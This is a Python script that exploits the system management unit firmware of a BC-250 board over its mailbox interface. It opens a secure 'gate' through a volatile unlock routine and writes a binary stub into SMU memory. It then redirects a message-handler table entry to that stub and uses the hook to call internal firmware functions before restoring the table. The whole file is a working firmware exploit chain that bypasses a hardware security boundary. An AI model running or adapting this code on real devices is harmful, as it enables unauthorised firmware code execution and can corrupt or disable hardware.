import sys,time,struct,pathlib
sys.path.insert(0,'/tmp/c03_exploit')
sys.path.insert(0,'/tmp/c03_exploit/scripts')
from bc250_smu import Bc250Smu,Bc250Mailbox
import run_c03_runtime_unlock as r
ROOT=pathlib.Path('/tmp/c03_exploit')
s=Bc250Smu(timeout=4.0)
for q in range(5):s._get_queue(q)._timeout=60.0

def rd(addr):
    st,val=s.sec_smn_read32(addr)
    if st!=Bc250Mailbox.SMU_RETURN_OK: raise RuntimeError(f'read {addr:#x} status {st:#x}')
    return val
def wr(addr,value):
    s.sec_set_smn_write_addr(addr); st,_=s.sec_smn_write32(value)
    if st!=Bc250Mailbox.SMU_RETURN_OK: raise RuntimeError(f'write {addr:#x} status {st:#x}')
    back=rd(addr)
    if back!=value: raise RuntimeError(f'verify {addr:#x}: {back:#010x} != {value:#010x}')

def local_wr32(addr,value):
    s.sec_set_write_ptr(addr); st,_=s.sec_write_through32(value)
    if st!=Bc250Mailbox.SMU_RETURN_OK: raise RuntimeError(f'local write {addr:#x} status {st:#x}')

def local_write_bytes(addr,data):
    data=bytearray(data)
    while len(data)%4: data.append(0)
    for off in range(0,len(data),4):
        local_wr32(addr+off,int.from_bytes(data[off:off+4],'little'))

def local_read32(addr):
    st,ret=s.send_message(3,0x27,[addr],check_status=False)
    if st!=Bc250Mailbox.SMU_RETURN_OK: raise RuntimeError(f'local read {addr:#x} status {st:#x}')
    return ret

def rpc_call(fn,*args):
    block=struct.pack('<7I',fn,*args,0)
    local_write_bytes(0x12080,block)
    st,ret=s.send_message(3,0x22,[0x7f],check_status=False)
    return st,ret

# Reuse an already-open gate if possible.
already=False
try:
    if s.sec_smn_read32(r.SECURE_PROBE_ADDRESS)[0]==Bc250Mailbox.SMU_RETURN_OK:
        already=True
except Exception:
    pass
print('gate_already_open',already)
if not already:
    u=r.C03VolatileUnlocker(s)
    print('preflight',u.capture_preflight())
    u.snapshot_ring_state()
    dead,_=u.discover_dead_zone();u.saved['chosen_dead_zone']=dead
    print('dead',hex(dead))
    virtual,physical=r.allocate_page();u.saved['virtual_dma_page']=virtual
    u.stage_and_transfer(physical);time.sleep(.2)
    st,val=s.sec_smn_read32(r.SECURE_PROBE_ADDRESS)
    print('secure probe',hex(st),hex(val))
    if st!=Bc250Mailbox.SMU_RETURN_OK: raise SystemExit('gate did not open')
    st,ret=s.send_message(3,0x22,[0x7f],check_status=False)
    print('stock rpc before hook',hex(st),hex(ret))
    if st!=0xFF: raise SystemExit('unexpected stock Q3 trigger status')

base=ROOT/'extracted/patch-candidates/c03-rpc-volatile'
stub=(base/'rpc_stub_v6.bin').read_bytes()
# Patch the writable Q3 handler-table entry for message 0x22.
table_addr=0x753c
payload_addr=0x00000e4c
print('lengths',len(stub),hex(payload_addr),hex(table_addr))
local_write_bytes(0x12000,stub)
got=b''.join(struct.pack('<I',local_read32(0x12000+i)) for i in range(0,len(stub),4))
got=got[:len(stub)]
print('stub readback',got.hex(),got==stub)
if got!=stub: raise SystemExit('stub write/readback mismatch')
table_old=local_read32(table_addr)
print('queue table old',hex(table_old))
if table_old!=0x1ba50: raise SystemExit(f'unexpected Q3 0x22 handler {table_old:#x}')
local_wr32(table_addr,0x12000)
table_new=local_read32(table_addr)
print('queue table new',hex(table_new))
if table_new!=0x12000: raise SystemExit('queue table patch failed')
# Safe loopback RPC: stock 0xe4c is retw.n and returns argument 0 unchanged.
st,ret=rpc_call(payload_addr,0xC03FA11,0,0,0,0)
print('loopback rpc',hex(st),hex(ret))
if st!=Bc250Mailbox.SMU_RETURN_OK: raise SystemExit('RPC hook/stub did not complete')
result=local_read32(0x12080+0x18)
print('loopback result',hex(result))
if result!=0xC03FA11: raise SystemExit('loopback result mismatch')
# Native C03 preconfiguration helpers.
st,ret=rpc_call(0x023A44,0,0,0,0,0)
print('preconfig first',hex(st),hex(ret))
if st!=Bc250Mailbox.SMU_RETURN_OK: raise SystemExit('preconfig first failed')
st,ret=rpc_call(0x023D28,0,0,0,0,0)
print('preconfig second',hex(st),hex(ret))
if st!=Bc250Mailbox.SMU_RETURN_OK: raise SystemExit('preconfig second failed')
local_wr32(table_addr,table_old)
print('queue table restored',hex(local_read32(table_addr)))
print('alive',s.alive())
